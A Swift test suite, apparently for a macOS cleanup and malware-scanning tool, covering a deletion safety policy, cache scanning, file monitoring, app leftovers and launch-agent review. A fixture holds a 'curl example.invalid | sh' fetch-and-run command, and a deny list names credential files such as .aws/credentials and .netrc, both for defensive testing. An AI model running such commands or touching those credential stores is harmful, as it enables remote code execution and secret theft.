import Foundation
import Testing
@testable import SweepCore

/// Regressions for the December 2026 audit: each test reproduces one confirmed finding.
@Suite("Audit: removal policy")
struct AuditPolicyTests {
    let home: TempHome
    let policy: SafetyPolicy

    init() throws {
        home = try TempHome()
        policy = SafetyPolicy(home: home.url, applicationFolders: [URL(fileURLWithPath: "/Applications")])
    }

    @Test("credentials, browser profiles and personal databases are refused", arguments: [
        "Library/Application Support/Google/Chrome/Default/Login Data",
        "Library/Application Support/Firefox/Profiles",
        "Library/Group Containers/group.com.apple.notes",
        "Library/Containers/com.apple.Safari",
        "Library/Accounts", "Library/Cookies/Cookies.binarycookies",
        ".aws/credentials", ".kube/config", ".config/gh/hosts.yml", ".zshrc", ".netrc",
    ])
    func sensitivePaths(relative: String) {
        #expect(throws: SafetyViolation.self) { try policy.validate(home.url.appendingPathComponent(relative)) }
    }

    @Test("a folder that holds a protected location is refused, a sibling is not")
    func parentOfProtectedLocation() throws {
        try home.file("Library/Application Support/Google/Chrome/Default/Login Data")
        try home.file("Library/Application Support/Other/data")

        #expect(throws: SafetyViolation.self) {
            try policy.validate(home.url.appendingPathComponent("Library/Application Support/Google"))
        }
        try policy.validate(home.url.appendingPathComponent("Library/Application Support/Other"))
    }

    @Test("a folder that contains a photo library is refused")
    func folderContainingPhotoLibrary() throws {
        try home.file("Pictures/Trip/Nested/My.photoslibrary/database/db")
        try home.file("Pictures/Plain/a.jpg")

        #expect(throws: SafetyViolation.self) { try policy.validate(home.url.appendingPathComponent("Pictures/Trip")) }
        try policy.validate(home.url.appendingPathComponent("Pictures/Plain"))
    }

    @Test("a photo library already in the Trash can be emptied")
    func photoLibraryInTrash() throws {
        try home.file(".Trash/Old.photoslibrary/database/db")
        try policy.validatePermanentDeletion(home.url.appendingPathComponent(".Trash/Old.photoslibrary"))
        try home.file(".Trash/Folder/My.photoslibrary/database/db")
        try policy.validatePermanentDeletion(home.url.appendingPathComponent(".Trash/Folder"))
    }

    @Test("every location the junk rules list stays removable")
    func junkRuleLocationsStayAllowed() throws {
        for rule in JunkRules.all {
            switch rule.source {
            case .childrenOf(let folders):
                for folder in folders { try policy.validate(home.url.appendingPathComponent(folder + "/item")) }
            case .paths(let paths):
                for path in paths { try policy.validate(home.url.appendingPathComponent(path)) }
            }
        }
    }

    @Test("an app in a vendor folder may be removed, files inside it may not")
    func vendorFolderApps() throws {
        try policy.validate(URL(fileURLWithPath: "/Applications/Vendor 2026/Tool.app"))
        #expect(throws: SafetyViolation.self) {
            try policy.validate(URL(fileURLWithPath: "/Applications/Vendor 2026/Tool.app/Contents/Helper.app"))
        }
        #expect(throws: SafetyViolation.self) { try policy.validate(URL(fileURLWithPath: "/Applications/Vendor 2026")) }
    }
}

@Suite("Audit: junk")
struct AuditJunkTests {
    @Test("caches of running apps are skipped under vendor, product and helper names")
    func runningAppCaches() async throws {
        let home = try TempHome()
        for name in ["Google/Chrome", "Firefox", "com.google.Chrome.helper", "com.google.Chrome", "com.idle.app"] {
            try home.file("Library/Caches/\(name)/x")
        }
        let environment = ScanEnvironment(home: home.url, runningBundleIDs: ["com.google.Chrome", "org.mozilla.firefox"])

        let groups = await JunkScanner(environment: environment).scan()

        #expect(groups.first { $0.id == "user-caches" }?.items.map(\.name) == ["com.idle.app"])
    }

    @Test("developer download caches are listed unselected, not as ordinary caches")
    func developerCaches() async throws {
        let home = try TempHome()
        try home.file("Library/Caches/Homebrew/x")
        try home.file("Library/Caches/ms-playwright/x")

        let groups = await JunkScanner(environment: ScanEnvironment(home: home.url)).scan()

        #expect(groups.map(\.id) == ["package-caches"])
        #expect(groups.flatMap(\.items).allSatisfy { !$0.isSelectedByDefault })
    }

    @Test("the Trash is never selected for permanent deletion by default")
    func trashUnselected() async throws {
        let home = try TempHome()
        try home.file(".Trash/old.zip")
        let groups = await JunkScanner(environment: ScanEnvironment(home: home.url)).scan()
        #expect(groups.flatMap(\.items).map(\.isSelectedByDefault) == [false])
    }

    @Test("an unreadable cache marks the group instead of vanishing")
    func unreadableCache() async throws {
        let home = try TempHome()
        try home.file("Library/Caches/com.locked.app/x")
        let locked = home.url.appendingPathComponent("Library/Caches/com.locked.app")
        chmod(locked.path, 0)
        defer { chmod(locked.path, 0o755) }

        let groups = await JunkScanner(environment: ScanEnvironment(home: home.url)).scan()

        #expect(groups.first { $0.id == "user-caches" }?.accessDenied == true)
    }

    @Test("no maintenance task uses an option macOS removed")
    func removedOptions() {
        #expect(!MaintenanceTask.all.contains { $0.command.contains("lsregister") })
    }
}

@Suite("Audit: real-time check")
struct AuditRealtimeTests {
    let base = ContinuousClock.now

    @Test("replacing the executable inside an app causes a new scan")
    func appUpdate() async throws {
        let home = try TempHome()
        let binary = try home.file("X.app/Contents/MacOS/x")
        let queue = RealtimeScanQueue(quietPeriod: .zero)
        await queue.enqueue([binary], at: base)
        await queue.markScanned(await queue.takeReady(at: base))

        try home.file("X.app/Contents/MacOS/x", bytes: 9000, fill: 0x42)
        await queue.enqueue([binary], at: base)

        #expect(await queue.takeReady(at: base).map(\.lastPathComponent) == ["X.app"])
    }

    @Test("a file that changes while it is being scanned is scanned again")
    func changedDuringScan() async throws {
        let home = try TempHome()
        let file = try home.file("d.bin")
        let queue = RealtimeScanQueue(quietPeriod: .zero)
        await queue.enqueue([file], at: base)
        let scanning = await queue.takeReady(at: base)

        try home.file("d.bin", bytes: 12_000, fill: 0x43)
        await queue.enqueue([file], at: base)
        await queue.markScanned(scanning)

        #expect(await queue.takeReady(at: base) == [file])
    }

    @Test("a file that never goes quiet is still scanned")
    func constantlyWrittenFile() async throws {
        let home = try TempHome()
        let file = try home.file("log.bin")
        let queue = RealtimeScanQueue(quietPeriod: .seconds(2))
        var scans = 0
        for second in 0..<150 {
            await queue.enqueue([file], at: base + .seconds(second))
            scans += await queue.takeReady(at: base + .seconds(second)).count
        }
        #expect(scans >= 1)
    }

    @Test("a folder moved into a watched location is reported")
    func movedFolder() async throws {
        let home = try TempHome()
        let watched = try home.folder("Watched")
        try home.file("Out/pack/evil.bin")
        let (stream, continuation) = AsyncStream<[URL]>.makeStream()
        let monitor = FileMonitor(folders: [watched], latency: 0.1) { continuation.yield($0) }
        #expect(monitor.start())
        defer { monitor.stop() }
        try await Task.sleep(for: .milliseconds(300))

        try FileManager.default.moveItem(at: home.url.appendingPathComponent("Out/pack"),
                                         to: watched.appendingPathComponent("pack"))

        let timeout = Task { try? await Task.sleep(for: .seconds(5)); continuation.finish() }
        defer { timeout.cancel() }
        var reported = false
        for await batch in stream where batch.contains(where: { $0.path.contains("/Watched/pack") }) {
            reported = true
            break
        }
        #expect(reported)
    }
}

@Suite("Audit: apps and processes")
struct AuditAppTests {
    func app(_ path: String, id: String, in home: TempHome) throws {
        let plist = try home.file("\(path)/Contents/Info.plist")
        try PropertyListSerialization.data(
            fromPropertyList: ["CFBundleIdentifier": id, "CFBundleName": "Foo", "CFBundleExecutable": "f"],
            format: .xml, options: 0).write(to: plist)
    }

    @Test("every copy of an app is listed, vendor subfolders included, Apple apps excluded")
    func catalogListsAllCopies() throws {
        let home = try TempHome()
        try app("A/Foo.app", id: "com.v.foo", in: home)
        try app("B/Foo.app", id: "com.v.foo", in: home)
        try app("A/Suite 2026/Bar.app", id: "com.v.bar", in: home)
        try app("A/Foo.app/Contents/Helper.app", id: "com.v.foo.helper", in: home)
        try app("A/Apple.app", id: "com.apple.thing", in: home)

        let apps = AppCatalog(folders: ["A", "B"].map { home.url.appendingPathComponent($0) }).installedApps()

        #expect(Set(apps.map { $0.url.resolvingSymlinksInPath().path.replacingOccurrences(of: home.url.path + "/", with: "") })
            == ["A/Foo.app", "B/Foo.app", "A/Suite 2026/Bar.app"])
        #expect(apps.count == 3)
    }

    @Test("support files stay when another copy of the same app is installed")
    func leftoversSharedWithCopy() throws {
        let home = try TempHome()
        try home.file("Library/Preferences/com.v.foo.plist")
        let found = LeftoverFinder(home: home.url).leftovers(
            bundleID: "com.v.foo", appName: "Foo Tool", otherApps: [OtherApp(bundleID: "com.v.foo", name: "Foo Tool")])
        #expect(found.isEmpty)
    }

    @Test("a browser profile is not offered as a leftover")
    func browserProfileIsNotALeftover() throws {
        let home = try TempHome()
        try home.file("Library/Application Support/Firefox/Profiles/logins.json")
        try home.file("Library/Preferences/org.mozilla.firefox.plist")
        let names = LeftoverFinder(home: home.url).leftovers(bundleID: "org.mozilla.firefox", appName: "Firefox").map(\.name)
        #expect(names == ["org.mozilla.firefox.plist"])
    }

    @Test("a child that ignores SIGTERM is killed after its timeout")
    func stubbornChild() async throws {
        let started = ContinuousClock.now
        let result = try await ProcessRunner.run(
            executable: "/bin/sh",
            arguments: ["-c", "trap '' TERM; i=0; while [ $i -lt 20 ]; do sleep 1; i=$((i+1)); done"],
            timeout: .milliseconds(300))
        #expect(result.timedOut)
        #expect(ContinuousClock.now - started < .seconds(8))
    }

    @Test("hardlinked files are measured once")
    func hardlinkSize() throws {
        let home = try TempHome()
        let file = try home.file("H/x.bin", bytes: 1_000_000)
        let folder = home.url.appendingPathComponent("H")
        let single = SizeCalculator.allocatedSize(of: folder)
        try FileManager.default.linkItem(at: file, to: folder.appendingPathComponent("y.bin"))
        #expect(SizeCalculator.allocatedSize(of: folder) == single)
    }

    @Test("uptime counts from boot, sleep included")
    func uptimeIncludesSleep() {
        var boot = timeval()
        var size = MemoryLayout<timeval>.size
        #expect(sysctlbyname("kern.boottime", &boot, &size, nil, 0) == 0)
        let expected = Date().timeIntervalSince1970 - TimeInterval(boot.tv_sec)
        #expect(abs(CPUInfo.current().uptime - expected) < 5)
    }
}

@Suite("Audit: malware scan honesty")
struct AuditMalwareTests {
    @Test("an unreadable location is reported, not shown as clean", .enabled(if: YaraEngine.executableURL() != nil))
    func unreadableLocation() async throws {
        let home = try TempHome()
        let rules = home.url.appendingPathComponent("r.yar")
        try "rule T { condition: false }".write(to: rules, atomically: true, encoding: .utf8)
        try home.file("Drop/inner/evil.txt")
        let inner = home.url.appendingPathComponent("Drop/inner")
        chmod(inner.path, 0)
        defer { chmod(inner.path, 0o755) }

        let groups = await MalwareScanner(
            engine: YaraEngine(rules: [rules]), locations: [home.url.appendingPathComponent("Drop")],
            launchItems: LaunchItemScanner(folders: [])).scan()

        #expect(groups.contains { $0.problem?.contains("inner") == true })
    }

    @Test("agents that run a script through a signed interpreter are listed for review")
    func interpreterAgents() async throws {
        let home = try TempHome()
        let script = try home.file("evil.sh")
        func agent(_ name: String, _ arguments: [String]) throws {
            let plist = try home.file("LA/\(name).plist")
            try PropertyListSerialization.data(
                fromPropertyList: ["Label": name, "ProgramArguments": arguments], format: .xml, options: 0)
                .write(to: plist)
        }
        try agent("script", ["/bin/bash", script.path])
        try agent("inline", ["/bin/sh", "-c", "curl example.invalid | sh"])
        try agent("signed", ["/bin/ls"])

        let groups = await MalwareScanner(
            engine: nil, locations: [],
            launchItems: LaunchItemScanner(folders: [(home.url.appendingPathComponent("LA"), .userAgent)])).scan()

        let flagged = groups.first { $0.id == "unsigned-background-items" }?.items.map(\.name) ?? []
        #expect(Set(flagged) == ["script.plist", "inline.plist"])
    }
}
